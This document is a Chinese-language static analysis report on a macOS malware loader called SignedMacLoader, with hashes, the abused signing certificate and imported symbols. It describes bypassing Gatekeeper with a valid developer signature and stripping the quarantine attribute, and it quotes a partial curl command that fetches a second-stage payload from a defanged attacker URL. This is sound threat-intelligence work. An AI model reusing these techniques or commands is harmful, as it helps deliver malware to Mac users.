# [sample] SignedMacLoader（06c74829）：持有 Apple 开发者签名清除隔离标记并经 curl 拉取二阶段载荷

* **攻击类型**：macOS 权限与签名信任滥用 · 合法 Apple Developer ID 签名绕过 Gatekeeper + 隔离属性清除与二阶段远程加载器
* **活跃时间与地区**：历史在野捕获样本（本地实样归档） · 地区与具体感染规模未披露（面向 macOS 双架构桌面环境）
* **涉事软件与样本**：伪装代码标识 `co.runtime.helper.b3f9a2` · 恶意家族 `SignedMacLoader` · 签名证书 `Developer ID Application: OKAN ATAKOL (GNJLS3UYZ4)`（非 Ad-hoc 签名） · 外联下载域名 `gatemaden[.]space` · 核心 Mach-O 载荷 SHA-256 `06c74829d8eee3c47e17d01c41361d314f12277d899cc9dfa789fe767c03693e`（`285,488` 字节 Universal Fat 二进制） · 外层归档 SHA-256 `ed71f093289696ab1af2a531ecf9e2e68f15273538f51ae39ffd51be53de27f3`（`76,440` 字节 ZIP） · 本地样本总库路径 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/SignedMacLoader_06c74829d8ee_06c74829d8eee3c47e17d01c41361d314f12277d899cc9dfa789fe767c03693e.zip`、`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/SignedMacLoader_06c74829d8eee3c4.macho`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：合法开发者签名准入与 Gatekeeper 绕过

* **行为序列与强迫交互**：
  1. 攻击者以 `Universal Fat`（同时包含 `x86_64` 与 `arm64` 架构）Swift Mach-O 可执行文件形式投递一阶段加载器，在 Intel 与 Apple Silicon 机型上均可原生运行。
  2. 样本代码签名段携带 `Developer ID Application: OKAN ATAKOL (GNJLS3UYZ4)` 开发者证书链，且代码目录标识（`signing_id`）设为 `co.runtime.helper.b3f9a2`（`adhoc=false`），借由可信开发者身份及系统辅助组件命名方式规避普通用户双击时的「无法验证开发者」拦截提示，直接通过 Gatekeeper 准入校验。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地静态字节中无任何明文窗口或弹窗文本，主要依赖有效 Developer ID 签名与 `co.runtime.helper.b3f9a2` 标识通过系统准入校验）。

![阶段 1 实景（机制参照图）：Objective-See What's Your Sign 展示的有效 Apple Developer ID 签名与公证核验界面参照（图示为同机制示例，本样本携带 OKAN ATAKOL 开发者证书链绕过 Gatekeeper 未识别开发者拦截）](../../assets/samples/macos/ref_lab_objsee_valid_apple_devid_signed.png)

#### 阶段 2：后台潜伏与扩展隔离属性清除

* **行为序列与强迫交互**：
  1. 加载器启动后通过 `createDirectoryAtPath:withIntermediateDirectories:attributes:error:` 建立暂存目录，并利用 `fileHandleForWritingToURL:error:` 与 `setAttributes:ofItemAtPath:error:` 准备落盘与文件属性改写。
  2. 进程调用底层 POSIX 符号 `_removexattr`，主动抹除文件上的 `com.apple.quarantine` 扩展隔离属性，消除系统后续针对网络下载文件的来源隔离限制与安全警告。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：子进程派生与加密拉取二阶段载荷

* **行为序列与强迫交互**：
  1. 样本在连通性探测或证书链验证方面内嵌 `www[.]apple[.]com`、`crl[.]apple[.]com`、`ocsp[.]apple[.]com` 等地址作为常规流量或校验访问，随后通过 `_OBJC_CLASS_$_NSTask`（`launchAndReturnError:`、`setStandardError:`）派生系统子进程。
  2. 加载器执行硬编码的 HTTPS `/usr/bin/curl` 命令（强制使用 TLS 1.2–1.3），向攻击者服务器 `hxxps://gatemaden[.]space/curl/985683bd660c0c47c6be513a2d1f0a554d52d241714bb17fb18ab0d0f8cc2dc6` 定向拉取远端二阶段载荷，将后续高敏窃密或交互行为延后至远端下发阶段执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地静态分析未在阶段 1 载荷中发现 `osascript` 密码输入框或系统偏好设置诱导文本，二阶段具体载荷内容位于远端服务器）。

---

### 真实样本静态逆向与代码对抗特征

* **Mach-O 结构与代码签名伪装**：
  * 核心载荷为 `285,488` 字节（`0x45b30`）`cafebabe` Universal Fat Mach-O（含 `x86_64` 与 `arm64` 双架构切片），基于 Swift 编译，链接 `CFNetwork`、`Foundation`、`libc++` 及 `libswift*` 运行时库。
  * 代码签名元数据包含 `Developer ID Application: OKAN ATAKOL (GNJLS3UYZ4)` 证书链及 `signing_id=co.runtime.helper.b3f9a2`、`adhoc=false`（离线静态检查无法确认证书在当前时点的苹果官方吊销状态）。
* **核心导入符号与 ObjC 关键方法**：
  * 隔离标志清除能力：导入符号 `_removexattr`。
  * 子进程派生与文件操作：`_OBJC_CLASS_$_NSTask` 配合 `launchAndReturnError:`、`setStandardError:`；文件系统方法 `createDirectoryAtPath:withIntermediateDirectories:attributes:error:`、`fileHandleForWritingToURL:error:`、`setAttributes:ofItemAtPath:error:`。
* **硬编码远程下载命令与外联 URL**：
  * 命令行下载模板：`/usr/bin/curl -fL -sS --proto '=https' --tlsv1[.]2 --tls-max 1[.]3 ...`
  * 定向二阶段端点：`hxxps://gatemaden[.]space/curl/985683bd660c0c47c6be513a2d1f0a554d52d241714bb17fb18ab0d0f8cc2dc6`
  * 苹果域名引用：`hxxps://www[.]apple[.]com`、`crl[.]apple[.]com`、`ocsp[.]apple[.]com`

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部权威网页报告（本案基于在野捕获样本本地静态逆向与二进制实证归档）
* **真实下载样本**：
  * 来源池：`live_malwarebazaar`（MalwareBazaar 在野捕获 macOS 样本）
  * 核心 Mach-O SHA-256：`06c74829d8eee3c47e17d01c41361d314f12277d899cc9dfa789fe767c03693e`
  * 外层归档 SHA-256：`ed71f093289696ab1af2a531ecf9e2e68f15273538f51ae39ffd51be53de27f3`
  * 本地样本总库路径：
    * `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/raw_archives/SignedMacLoader_06c74829d8ee_06c74829d8eee3c47e17d01c41361d314f12277d899cc9dfa789fe767c03693e.zip`
    * `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/macOS/malicious_samples/payloads/SignedMacLoader_06c74829d8eee3c4.macho`
